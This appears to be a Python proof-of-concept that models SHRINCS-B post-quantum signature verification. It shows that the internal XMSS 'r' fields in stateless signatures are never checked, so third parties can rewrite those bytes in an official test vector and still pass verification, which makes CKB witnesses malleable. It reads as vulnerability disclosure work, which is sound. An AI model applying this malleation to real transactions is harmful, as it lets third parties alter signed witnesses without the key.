#!/usr/bin/env python3
"""Clean-room stdlib verification and malleability demonstration for Family B XMSS `r`.

Models the exact Family B SHRINCS-B verification algorithm shared by:
  - PIN-R1-famB-lock   (XuJiandong/shrincs-lock @ d9326f52, using shrincs-rs 1.1.0)
  - PIN-R1-famB-rs     (XuJiandong/shrincs-rs @ f597f799)
  - PIN-R1-famB-c      (BlockstreamResearch/shrincs-c @ 345b0a64)
  - PIN-R1-famB-cpp    (BlockstreamResearch/shrincs-cpp @ 7643d953)
  - PIN-R1-famB-ledger (DmitriiKJ/ledger_shrincs @ 197c36ef)
  - PIN-R1-famB-spec   (BlockstreamResearch/shrincs-specification @ 85e77944)

Demonstrates that all 32*D bytes of internal XMSS WOTS+C `r` fields
(64 B in SHRINCS-B/L; 128 B in SHRINCS-B32) are serialized in every stateless
signature yet completely unverified because `is_internal == true` bypasses
H_msg hashing and performs no canonical zero check.

On official KAT Vector 0 (SHRINCS-B_pass.rsp, 2568 B):
  - Any third party with zero secret key and zero hash work can rewrite
    sig[1600:1632] (Layer 0 r) and sig[2084:2116] (Layer 1 r) to any of
    2^512 values; every mutation verifies identically to the same pk_root.
  - Under CKB shrincs-lock's CKB_TX_MESSAGE_ALL (which excludes WitnessArgs.lock),
    the signing message is unchanged, shrincs_verify::<SHRINCS_B> returns true,
    and CKB's blake2b("ckb-default-hash") witness commitment changes for each
    malleated witness.
  - Contrast: flipping 1 bit of stateful `r` (KAT Vector 1, is_internal=false)
    causes immediate verification failure.

Uses only Python 3 standard library. Does not execute any upstream code.
"""

import hashlib
import struct
from typing import List, Optional, Tuple

# --- SHRINCS-B parameters ---
N = 16
R_LEN = 32
W = 256
L = 16
SWN = 2040
HSF = 141
HSL = 24
D = 2
H_PRIME = HSL // D  # 12
T = 9245141
B = 24
K = 6
M_MAX = 91
MARGIN = 7

WOTS_SIGN_LEN = R_LEN + 4 + L * N            # 292
XMSS_SIGN_LEN = WOTS_SIGN_LEN + H_PRIME * N  # 484
PORS_SIGN_LEN = R_LEN + (K + M_MAX) * N      # 1584
SL_SIZE = N + PORS_SIGN_LEN + XMSS_SIGN_LEN * D  # 2568

SHRINCS_C = 256 // B  # 10
XOF_OFFSET_BITS = ((((1 << B) * K + T - 1) // T) + MARGIN) * B + 16  # 448
XOF_BLOCK_IDX = (XOF_OFFSET_BITS + 32 + 255) >> 8  # 2

# Address types
SF_WOTS_HASH = 0x00
SF_WOTS_PK = 0x01
SF_TREE = 0x02
SF_WOTS_GRIND = 0x03
SF_H_MSG = 0x04
PORS_HASH = 0x06
PORS_TREE = 0x07
PORS_PK = 0x08
PORS_XOF = 0x0A
SL_WOTS_HASH = 0x0B
SL_WOTS_PK = 0x0C
SL_TREE = 0x0D
SL_WOTS_GRIND = 0x0E
SL_H_MSG = 0x0F
ROOT = 0x11

# --- Official KAT vectors from PIN-R1-famB-rs tests/SHRINCS-B_pass.rsp ---
# Blob SHA: 080717a4ad7c960522bca7a2bd3a11490f4ebeaa (CC0-1.0)
KAT_MSG = bytes.fromhex(
    "7eb9595745eef0fb6864e41ae567756a"
    "3a26df8efebf45323bb73c538c83477c"
    "f5"
)
KAT_PK_SEED = bytes.fromhex("86a4abe2d6843d69781f7d9e80b5ec61")
KAT_PK_ROOT = bytes.fromhex("676af2690351fb38253dbe470f61e7e1")

# Count 0: SHRINCS-B stateless signature (2568 bytes), wrapped <= 64 hex chars/line
KAT_SIG0_STATELESS = bytes.fromhex("".join([
    "f0e7eb207f53cd096f71dd728f2c081c6f489118146f35af36159e5687560d7c",
    "aa478f7d3d0a92d009be2a8241b3ef05c179330610b4421a87592ddb8600fa3b",
    "a9e0972fdcca18ca4f8ae305b10a4f15dae191ed24ca373b630590aaa0ef2739",
    "2025708affcea6bec3c60609a4097c671c09345e57395e854091ef3f9757b492",
    "0f19f7ee92de29ad3c36fefc61f1a18e1c7b2e12d2497474ef400b4945b430a3",
    "16a7a7220f7aa16a4c29994ed40246039d133bbdc325cb52bb6992de5353c8c6",
    "859638ef502cb80dc7ae367d761f2274cde2791ac471307b89b15d00ef5a4e2e",
    "98f5966eaf38bd1cba25cea07c7efaacb6ba0ec5ea679cb801dc226a4b54a8a0",
    "fec00bf50d6f91e9a82fd3c63056be173cf646628d505096fafd13afc834cca4",
    "5a7d86a26878be18f6c159739a6f3ab9ded271193417cb9366cd66ea4cc326bf",
    "6778eba600dadbb295676baef95dfc113efa63e485d186f08369f3c7c4070b52",
    "7b4376fd0635dd4cb005ad1e8cc02a3e4d38da9f6383d87eacd5183d8a67d6ba",
    "644ea3b1f4354a596e21e513becddd19a050f1927e9a5eb59957dd13d0b02406",
    "c0365f5ce6c48a63203fded3d606676cc39f2d6a8bf435ec4e34066dd67e6aa8",
    "cd74c8237fa46ec69405f254bc1ee35c8c8b629681bd4e9f104a88d72e0b2e6f",
    "30ee779a1e0a03652d91385cf0df21f9e43748afae210cfb1da51f959f314680",
    "720897d50a0fc53778e1acc3828c4f9aceb4c862202c0f126a5d26ea959ab9fa",
    "ba3f6193735008065c48a41b3af7bb4ddc8c88b939b82549b29bdddf34242c9e",
    "434785a34d603cbcf9279cdfe8b287de82093349e478cbe8545ef6fac2a05b8b",
    "258f3d9768afc39e8709d0116ad82bbae07c066ea0dad84a508ccf11926d9b18",
    "e02d1a3c6883379bb80eabe8ef863695d8f97fa56b08cabf1e02d4dbd326f561",
    "d49fb98a39c28f49f96d3d5874f7044c4794f1854acd1ef9910e52018d673db0",
    "cc90d6e0c45301815a6777b1e2e5924c2a0ea11261f365e4d45cde31ba2ad636",
    "9d392528bb377b5dfcd699725656e0a3ad0ddd0070e49ddc75c8d8d35f12d0e5",
    "39ebf96860a4e057718ec4e3810a31bf9fdb8a3c0bdffceaf1e85c3a7f360fab",
    "afa1789bfdac840fb5f65f20b59790c7cbe01b6f9c6832fde8d3a2892f40a4d6",
    "a12e33c30ac27da75644bd940767016a5445dbe642d7bacce17f216988e48367",
    "28d06945b6d83aa5cda2760ebd3edbdcb0b47ae63b574288cf9137d3fc87827f",
    "3522283955855d269ea191b96d22fb64098d6919c4c2aa551459790d825ce783",
    "48a1bef45b8f34d43a0c795f8cddb1b2b24876cfe058ea6b1acb71b0e2e662af",
    "50da8dae54a4990b4ae122368fb83e61fc19c0ccb28d4cdb642cb3d414faf866",
    "7bec20a7f65e1b01c4b0c7a6377b863f549dd6734767b3d0b37ba0036eaa41d9",
    "03f01401a4606fcfacd71cf918c762eb1cca1bbd298ff7210a02ec5f35b15f75",
    "cedae53eecd248fd9246ba5e21290939149158810c2711b747b9a357b4c8fa42",
    "7892cb3bac254fe40aee66fd1686e78683ef4ec8b817f0527601a7f82eb774a0",
    "6cf35d984f1ab19874aa382408a9d0dd3dd50c37f2fa1c73393fe6b70f102f25",
    "da23f85afa32fdd9e47d71966a331805f92bf08f26daadcdaa52a47e10d8d09a",
    "5f5dfb6f12daaacd938e88032fe1ade2c1c8ddf906777fb4f538fe7ad537759f",
    "27732206787dba19624143c177b2a5e5f23c19906584fa6335b50c226b818064",
    "64371f28f6cadd3bb2f6939c4681ba915dc90d00cd393db589f5f90d975b7f5e",
    "9c5c67ae18cfbb8d8f9aed24aa04d5798031a8049f6aa7ed281176d7d6e8a9ea",
    "cae6c31fd1b7c04ada71ec4d519177910aa18aa5807ca9bd393b9f5adfb0487e",
    "57e27b838d7a2127adc0a2698c9ab089d97a20e320537c7788fbf8d892c80175",
    "0cb1b037658996a23a5673cd3e8006cc7e476aad0104ff994de5281f0fffb51a",
    "c5902a2ae74fa6fcb506b417f87fe772127de4943f47044fe4cb671a1576c0e3",
    "2f7b0a178a2b284d0862bb1638c5afc3c8ba7074d907b5537a7601a96f51b47a",
    "bdc93035e5b9a3531b3134dca5e00f7e1e3e7e3e16d93ca866a716b223109417",
    "1568d5bbab88edd2c5644401c95e543b00e3c7075bf7640e1afb6e012738b3ce",
    "a5ee59801b506427760e929ca6fc9ef1f6090cb9c54a286aa28409c75d351212",
    "73b26c07566405897107f8242b205b4600000000000000000000000000000000",
    "dd3cefa563b4d0d706888e5b0693fa7febaacd3926bf5cf5b5fea9685128032a",
    "000002403c008b8b66034f18e0c817fcf08ed0b663cae505060909e843b39893",
    "3061eb97a875ac871182f628e8bbee4e5725d66de9acdc6d324f0c556a858d23",
    "ebf85748e399f35861c59218152dc291331c184e6659e3977801a739d7a22d2d",
    "0a0503e90ab3e3c559ed88292b470247312762e526a13180fc5b0c4193c8f0c0",
    "c161f202c0003c160aaf9d83c5f06506e0576e02872c4851190ee3903755c95e",
    "5d397ea25ec0caec7a6919d77bb46aaf1f03a566ee584415e97f0ae352ffb111",
    "4b0c087b9cb2e98f0150b9133ad4f57e19ae2816e1674964f14f179e5429162a",
    "ec975705dee46dfb8909e1291e6acd45995a3b7e3291275873d49e5f406142d5",
    "af1d567bdd7dbdbfb21aec5dcdf1acace2f9cead3f2ffd37a80e10a2b9af3f7b",
    "396917d3e678e83ef2459415d93313195b1078bdfff16322dc4ba8090a96c670",
    "75662a4283ab054731a749f59621e5dec5a0b6058a8f87a0f1134f289f5e37bf",
    "4910185bdc31830f942dfa49439eb87dc78fe6a0a7b18e45eeaebf5dcd2c2114",
    "31e8acee455725e3804305ed97fc2e213cff4af32653aff6806201ac20f4d6ed",
    "aabf0d3bec05acab8bf87dbeba8fb56b3b17936d0be49ab6b61d9d60abfb558d",
    "c057afd04af0bbfdd9f39ec9c8565dcbbb17c2248121da8a1309cadabfbc3786",
    "75582302000000d4ce3b97c32d011f658503b31c6b66cd0d6013ebb69efe799b",
    "3689fcb581ee8406a8174a32821ee449ac62f29ff787054f4f7f45fc4dda6464",
    "587231182f49a487885532b91a5cd553ce94e76b5abc9aa4291f974070812820",
    "23f5fcc511d986ff1cd5001046deeaa21d2a71250847ad409b77aa4fef78b230",
    "c17fc017a6bb30bf2281055242883428ecd87548fa560cf93afe7a2f606eb9d2",
    "b563145947161631b7087a742b4722ccac74b02332406840c7b4cfa339c80295",
    "59ca4c0ec2231c048d63a24ed3dad43617a7349719e64d8b90d2316a12e1c2f6",
    "4e1996e34fe4c15ac93f0d2420351b62c2b98f9cb016ec5b62bea643cd461b54",
    "6a3636e956e9f367c372db90cb9a15b6e5e49f1ca53ffe6b4464b3576ec56331",
    "7aaaac247a64162f54e99f5f512196d8982814363ecc527821c2de05f8cfd0c1",
    "93a16631dffd093d92dc79d766ba62c1ad61bd4b66e9aed8aa5b43e1a9245c3f",
    "98c3c00f5e9831331743a48a614b5d6dd4bed2dcba116ccfe1d1f3ee313fe9eb",
    "2fe4df6bedc606738b4aa8039b2f23fa3ed254da2dfbd717c35f394dbcac1937",
    "5a5e8c14d521658ad845e98c2a1d5459ff3b851598c92a9480e8f2067714d4f3",
    "0cd51a392599d527",
]))

# Count 1: SHRINCS-B stateful signature q=1 (324 bytes)
KAT_SIG1_STATEFUL = bytes.fromhex("".join([
    "8ca48cbeddd0e177e42bacc41efbf405405f8bbaddf939a6caa56ef7a9703641",
    "ab19c7a292abe8b31ad4bef60bacfa21000008ff558651c4fe5326c24072fa35",
    "67d8da74a27b2fc45c92c732466d8cd01d7e8d0db75ec8fa46de640b2ce8400d",
    "ba86944ed3f16d7d06110422f3d5da643e303b771d3f04ffb0c7bb8a5325feda",
    "a390ccf4d0be075d88cbd062694937abe641d5af767f84f7551b49f789b2a07a",
    "7173880221019d37bedb116ca1c9c303b7ed03f6e8073ea43606288da93e3931",
    "e51be99ceac241478c656dcb3213d2acc2e01e7f193ebf3365cd8e083d7e99df",
    "5968401c3215eb2c69f947d9f7b9d8cc4e519edfcad6162aefc2c26e27a4bef2",
    "254b51db56fbe0973b0e8265616a2a2f1e28fdcb630e44cb545b1d34982cfb1b",
    "676a7989ff66e536a6468ddcc652b2dde55f008556dfb5a3679b190817017a1a",
    "445b926e",
]))


# --- Address and hash helpers ---
def set_layer(adrs: bytearray, layer: int) -> None:
    adrs[0:4] = struct.pack(">I", layer)


def set_tree(adrs: bytearray, tree1: int, tree2: int) -> None:
    adrs[4:8] = struct.pack(">I", tree1)
    adrs[8:16] = struct.pack(">Q", tree2)


def set_type_and_clear(adrs: bytearray, typ: int) -> None:
    adrs[16:20] = struct.pack(">I", typ)
    adrs[20:32] = b"\x00" * 12


def set_keypair(adrs: bytearray, kp: int) -> None:
    adrs[20:24] = struct.pack(">I", kp)


def set_chain(adrs: bytearray, ch: int) -> None:
    adrs[24:28] = struct.pack(">I", ch)


def set_hash_addr(adrs: bytearray, h: int) -> None:
    adrs[28:32] = struct.pack(">I", h)


def set_tree_height(adrs: bytearray, ht: int) -> None:
    adrs[24:28] = struct.pack(">I", ht)


def set_tree_index(adrs: bytearray, idx: int) -> None:
    adrs[28:32] = struct.pack(">I", idx)


def base_ctx(pk_seed: bytes) -> bytes:
    return pk_seed + b"\x00" * 48


def tw_hash(prefix: bytes, adrs: bytearray, data: bytes) -> bytes:
    return hashlib.sha256(prefix + bytes(adrs) + data).digest()[:N]


def tw_hash32(prefix: bytes, adrs: bytearray, data: bytes) -> bytes:
    return hashlib.sha256(prefix + bytes(adrs) + data).digest()


def chain(m: bytes, start: int, steps: int, prefix: bytes, adrs: bytearray) -> bytes:
    out = m
    for i in range(start, start + steps):
        set_hash_addr(adrs, i)
        out = tw_hash(prefix, adrs, out)
    return out


def wots_pk_from_sig(sig: bytes, message: bytes, pk_root: bytes, prefix: bytes,
                     adrs: bytearray, keypair: int, sf: bool, is_internal: bool) -> Optional[bytes]:
    wots_hash = SF_WOTS_HASH if sf else SL_WOTS_HASH
    wots_pk = SF_WOTS_PK if sf else SL_WOTS_PK
    h_msg_type = SF_H_MSG if sf else SL_H_MSG
    grind_type = SF_WOTS_GRIND if sf else SL_WOTS_GRIND

    r = sig[:R_LEN]
    ctr = struct.unpack(">I", sig[R_LEN:R_LEN + 4])[0]
    offset = R_LEN + 4

    # When is_internal is True (XMSS layers 0..D-1), `r` is completely ignored!
    if is_internal:
        digest = message[:N]
    else:
        set_type_and_clear(adrs, h_msg_type)
        digest = tw_hash(prefix, adrs, r + pk_root + message)

    set_type_and_clear(adrs, grind_type)
    set_keypair(adrs, keypair)
    digits = list(tw_hash(prefix, adrs, digest + struct.pack(">I", ctr)))
    if sum(digits) != SWN:
        return None

    pk_parts = bytearray()
    for i in range(L):
        set_type_and_clear(adrs, wots_hash)
        set_keypair(adrs, keypair)
        set_chain(adrs, i)
        sig_i = sig[offset:offset + N]
        offset += N
        pk_parts.extend(chain(sig_i, digits[i], (W - 1) - digits[i], prefix, adrs))

    set_type_and_clear(adrs, wots_pk)
    set_keypair(adrs, keypair)
    return tw_hash(prefix, adrs, bytes(pk_parts))


def extract_bits(buf: bytes, start_bit: int, count: int) -> int:
    res = 0
    for i in range(count):
        b = start_bit + i
        bit = (buf[b // 8] >> (7 - (b % 8))) & 1
        res = (res << 1) | bit
    return res


def pors_msg_to_indices(digest: bytes, adrs: bytearray, prefix: bytes) -> Tuple[List[int], bytes]:
    set_type_and_clear(adrs, PORS_XOF)
    xof_out = bytearray()
    indices: List[int] = []
    blk = 0
    while True:
        block = tw_hash32(prefix, adrs, digest + struct.pack(">I", blk))
        if blk < XOF_BLOCK_IDX:
            xof_out.extend(block)
        for i in range(SHRINCS_C):
            if len(indices) == K:
                break
            cand = extract_bits(block, i * B, B)
            if cand < T and cand not in indices:
                indices.append(cand)
        if blk >= XOF_BLOCK_IDX and len(indices) == K:
            indices.sort()
            return indices, bytes(xof_out)
        blk += 1


def pors_octopus(indices: List[int]) -> Optional[List[Tuple[int, int]]]:
    s = T - (1 << (B - 1))
    I = [(0, i) for i in indices if i < 2 * s]
    P = [(1, i - s) for i in indices if i >= 2 * s]
    A: List[Tuple[int, int]] = []
    for cur_lvl in range(B):
        P_next = []
        j = 0
        while j < len(I):
            idx = I[j][1]
            sib = idx ^ 1
            if j + 1 < len(I) and I[j + 1][1] == sib:
                j += 2
            else:
                if len(A) >= M_MAX:
                    return None
                A.append((cur_lvl, sib))
                j += 1
            P_next.append((cur_lvl + 1, idx >> 1))
        I = P_next + P
        P = []
        if len(I) == 1 and I[0][1] == 0:
            break
    return A


def pors_pk_from_sig(pors_sig: bytes, indices: List[int], prefix: bytes, adrs: bytearray) -> bytes:
    offset = R_LEN
    s = T - (1 << (B - 1))
    I = []
    P = []
    for idx in indices:
        sk_i = pors_sig[offset:offset + N]
        offset += N
        set_type_and_clear(adrs, PORS_HASH)
        set_keypair(adrs, 0)
        set_tree_height(adrs, 0)
        set_tree_index(adrs, idx)
        val = tw_hash(prefix, adrs, sk_i)
        if idx < (s << 1):
            I.append((0, idx, val))
        else:
            P.append((1, idx - s, val))

    for cur_lvl in range(B):
        paired = [False] * len(I)
        for i in range(len(I)):
            if i + 1 < len(I) and I[i + 1][1] == (I[i][1] ^ 1):
                paired[i] = True
                paired[i + 1] = True
        P_next = []
        for i in range(len(I)):
            idx = I[i][1]
            if paired[i] and (idx & 1) == 0:
                continue
            set_type_and_clear(adrs, PORS_TREE)
            set_keypair(adrs, 0)
            set_tree_height(adrs, cur_lvl + 1)
            set_tree_index(adrs, idx >> 1)
            if paired[i]:
                parent = tw_hash(prefix, adrs, I[i - 1][2] + I[i][2])
            else:
                auth_val = pors_sig[offset:offset + N]
                offset += N
                if (idx & 1) == 0:
                    parent = tw_hash(prefix, adrs, I[i][2] + auth_val)
                else:
                    parent = tw_hash(prefix, adrs, auth_val + I[i][2])
            P_next.append((cur_lvl + 1, idx >> 1, parent))
        I = P_next + P
        P = []
        if len(I) == 1 and I[0][1] == 0:
            break

    set_type_and_clear(adrs, PORS_PK)
    return tw_hash(prefix, adrs, I[0][2])


def parse_idx(xof_out: bytes) -> Tuple[List[int], List[int]]:
    idx = extract_bits(xof_out, XOF_OFFSET_BITS, HSL)
    tree_idx = []
    leaf_idx = []
    for _ in range(D):
        leaf_idx.append(idx & ((1 << H_PRIME) - 1))
        idx >>= H_PRIME
        tree_idx.append(idx)
    return tree_idx, leaf_idx


def verify_stateless(msg_bytes: bytes, sig: bytes, pk_seed: bytes, pk_root: bytes) -> Tuple[bool, bytes]:
    if len(sig) != SL_SIZE:
        return False, b""
    adrs = bytearray(32)
    sf = sig[:N]
    pors_sig = sig[N:N + PORS_SIGN_LEN]
    prefix = base_ctx(pk_seed)

    set_type_and_clear(adrs, SL_H_MSG)
    digest = tw_hash32(prefix, adrs, pors_sig[:R_LEN] + pk_root + msg_bytes)
    indices, xof_out = pors_msg_to_indices(digest, adrs, prefix)
    oct_path = pors_octopus(indices)
    if oct_path is None:
        return False, b""

    offset_back = PORS_SIGN_LEN - N
    for _ in range(len(oct_path), M_MAX):
        if any(b != 0 for b in pors_sig[offset_back:offset_back + N]):
            return False, b""
        offset_back -= N

    tree_idx, leaf_idx = parse_idx(xof_out)
    set_layer(adrs, 0)
    set_tree(adrs, 0, tree_idx[0] * (1 << H_PRIME) + leaf_idx[0])
    msg = pors_pk_from_sig(pors_sig, indices, prefix, adrs)

    offset = N + PORS_SIGN_LEN
    for layer in range(D):
        xmss_sig = sig[offset:offset + XMSS_SIGN_LEN]
        offset += XMSS_SIGN_LEN
        wots_sig = xmss_sig[:WOTS_SIGN_LEN]
        auth = xmss_sig[WOTS_SIGN_LEN:]
        set_layer(adrs, layer)
        set_tree(adrs, 0, tree_idx[layer])

        node = wots_pk_from_sig(wots_sig, msg, pk_root, prefix, adrs, leaf_idx[layer], sf=False, is_internal=True)
        if node is None:
            return False, b""
        idx = leaf_idx[layer]
        for i in range(H_PRIME):
            set_type_and_clear(adrs, SL_TREE)
            set_tree_height(adrs, i + 1)
            set_tree_index(adrs, idx >> 1)
            auth_node = auth[i * N:(i + 1) * N]
            if (idx & 1) == 0:
                node = tw_hash(prefix, adrs, node + auth_node)
            else:
                node = tw_hash(prefix, adrs, auth_node + node)
            idx >>= 1
        msg = node

    set_layer(adrs, 0)
    set_tree(adrs, 0, 0)
    set_type_and_clear(adrs, ROOT)
    root = tw_hash(prefix, adrs, sf + msg)
    return (root == pk_root), root


def verify_stateful_q1(msg_bytes: bytes, sig: bytes, pk_seed: bytes, pk_root: bytes) -> bool:
    adrs = bytearray(32)
    sl = sig[:N]
    wots_sig = sig[N:N + WOTS_SIGN_LEN]
    auth = sig[N + WOTS_SIGN_LEN:]
    prefix = base_ctx(pk_seed)
    set_layer(adrs, 0)
    set_tree(adrs, 0, 0)
    node = wots_pk_from_sig(wots_sig, msg_bytes, pk_root, prefix, adrs, 1, sf=True, is_internal=False)
    if node is None:
        return False
    set_type_and_clear(adrs, SF_TREE)
    set_tree_height(adrs, HSF)
    set_tree_index(adrs, 0)
    sf = tw_hash(prefix, adrs, node + auth[:N])
    set_type_and_clear(adrs, ROOT)
    root = tw_hash(prefix, adrs, sf + sl)
    return root == pk_root


def molecule_witness_args(lock_sig: bytes) -> bytes:
    """Minimal Molecule table encoding of WitnessArgs { lock: Some(lock_sig), input_type: None, output_type: None }."""
    lock_opt = struct.pack("<I", len(lock_sig)) + lock_sig
    off0 = 16  # 4B total_size + 3 * 4B field offsets
    off1 = off0 + len(lock_opt)
    off2 = off1  # input_type: None (0 bytes)
    total = off2  # output_type: None (0 bytes)
    return struct.pack("<IIII", total, off0, off1, off2) + lock_opt


def ckb_witness_commitment(witness_bytes: bytes) -> str:
    """CKB blake2b-256 hash with 'ckb-default-hash' personalization over the serialized witness."""
    return hashlib.blake2b(witness_bytes, digest_size=32, person=b"ckb-default-hash").hexdigest()


def main() -> None:
    print("=== Family B Bug #6: Unverified Internal XMSS `r` Fields (Witness Malleability) ===")
    l0_r_off = N + PORS_SIGN_LEN               # 1600
    l1_r_off = l0_r_off + XMSS_SIGN_LEN        # 2084
    print(f"SHRINCS-B SL_SIZE         : {SL_SIZE} B")
    print(f"Layer-0 internal r slice  : sig[{l0_r_off}:{l0_r_off + R_LEN}] (32 B)")
    print(f"Layer-1 internal r slice  : sig[{l1_r_off}:{l1_r_off + R_LEN}] (32 B)")
    print(f"Original Layer-0 r        : {KAT_SIG0_STATELESS[l0_r_off:l0_r_off + R_LEN].hex()}")
    print(f"Original Layer-1 r        : {KAT_SIG0_STATELESS[l1_r_off:l1_r_off + R_LEN].hex()}")
    print()

    # 1. Verify original + 4 zero-work third-party mutations
    mutations = [
        ("Original KAT Vector 0", KAT_SIG0_STATELESS),
        (
            "1-bit flip in Layer-0 r[0]",
            KAT_SIG0_STATELESS[:l0_r_off]
            + bytes([KAT_SIG0_STATELESS[l0_r_off] ^ 0x01])
            + KAT_SIG0_STATELESS[l0_r_off + 1:],
        ),
        (
            "All-zero Layer-0 & Layer-1 r (64 B)",
            KAT_SIG0_STATELESS[:l0_r_off] + (b"\x00" * R_LEN)
            + KAT_SIG0_STATELESS[l0_r_off + R_LEN:l1_r_off] + (b"\x00" * R_LEN)
            + KAT_SIG0_STATELESS[l1_r_off + R_LEN:],
        ),
        (
            "All-0xFF Layer-0 & Layer-1 r (64 B)",
            KAT_SIG0_STATELESS[:l0_r_off] + (b"\xff" * R_LEN)
            + KAT_SIG0_STATELESS[l0_r_off + R_LEN:l1_r_off] + (b"\xff" * R_LEN)
            + KAT_SIG0_STATELESS[l1_r_off + R_LEN:],
        ),
        (
            "Arbitrary 64 B third-party payload",
            KAT_SIG0_STATELESS[:l0_r_off] + b"UNVERIFIED_LAYER0_R_PAYLOAD_32B!"
            + KAT_SIG0_STATELESS[l0_r_off + R_LEN:l1_r_off] + b"UNVERIFIED_LAYER1_R_PAYLOAD_32B!"
            + KAT_SIG0_STATELESS[l1_r_off + R_LEN:],
        ),
    ]

    print("[1] Zero-Work, Zero-Secret-Key Malleability on Official KAT Vector 0:")
    seen_wit_hashes = set()
    for label, sig in mutations:
        ok, root = verify_stateless(KAT_MSG, sig, KAT_PK_SEED, KAT_PK_ROOT)
        wit = molecule_witness_args(sig)
        wit_hash = ckb_witness_commitment(wit)
        sig_sha = hashlib.sha256(sig).hexdigest()[:32]
        seen_wit_hashes.add(wit_hash)
        print(f"  - {label}:")
        print(f"      verify={ok} | root={root.hex()} | sig_sha256[:16]={sig_sha}")
        print(f"      CKB WitnessArgs blake2b('ckb-default-hash')={wit_hash}")
        assert ok and root == KAT_PK_ROOT
    assert len(seen_wit_hashes) == len(mutations)
    print(f"  => All {len(mutations)} distinct signatures verify to identical pk_root with {len(seen_wit_hashes)} distinct CKB witness hashes!")

    # 2. Contrast with stateful path (is_internal=False): r IS bound via SF_H_MSG
    print()
    print("[2] Control Check — Stateful Path (KAT Vector 1, q=1, is_internal=False):")
    ok_sf_orig = verify_stateful_q1(KAT_MSG, KAT_SIG1_STATEFUL, KAT_PK_SEED, KAT_PK_ROOT)
    mut_sf = bytearray(KAT_SIG1_STATEFUL)
    mut_sf[N] ^= 0x01  # Flip 1 bit of stateful WOTS+C r[0]
    ok_sf_flip = verify_stateful_q1(KAT_MSG, bytes(mut_sf), KAT_PK_SEED, KAT_PK_ROOT)
    print(f"  - Original stateful Vector 1       : verify={ok_sf_orig}")
    print(f"  - 1-bit flip in stateful r[0]      : verify={ok_sf_flip} (REJECTED — bound by SF_H_MSG)")
    assert ok_sf_orig and not ok_sf_flip

    # 3. Parameter-set summary of unverified wire bytes
    print()
    print("[3] Unverified Internal XMSS `r` Byte Offsets Across All Family B Parameter Sets:")
    params = [
        ("SHRINCS-B", 16, 2, 12, 6, 91),
        ("SHRINCS-L", 64, 2, 12, 6, 91),
        ("SHRINCS-B32", 16, 4, 8, 11, 111),
    ]
    for name, l_c, d_layers, h_p, k_p, m_m in params:
        wots_len = R_LEN + 4 + l_c * N
        xmss_len = wots_len + h_p * N
        pors_len = R_LEN + (k_p + m_m) * N
        sl_sz = N + pors_len + d_layers * xmss_len
        slices = [f"[{N + pors_len + i * xmss_len}:{N + pors_len + i * xmss_len + R_LEN})" for i in range(d_layers)]
        total_r = R_LEN * d_layers
        print(f"  - {name:11s}: SL_SIZE={sl_sz:4d} B | unverified={total_r:3d} B (2^{total_r * 8} variants) | slices={', '.join(slices)}")


if __name__ == "__main__":
    main()
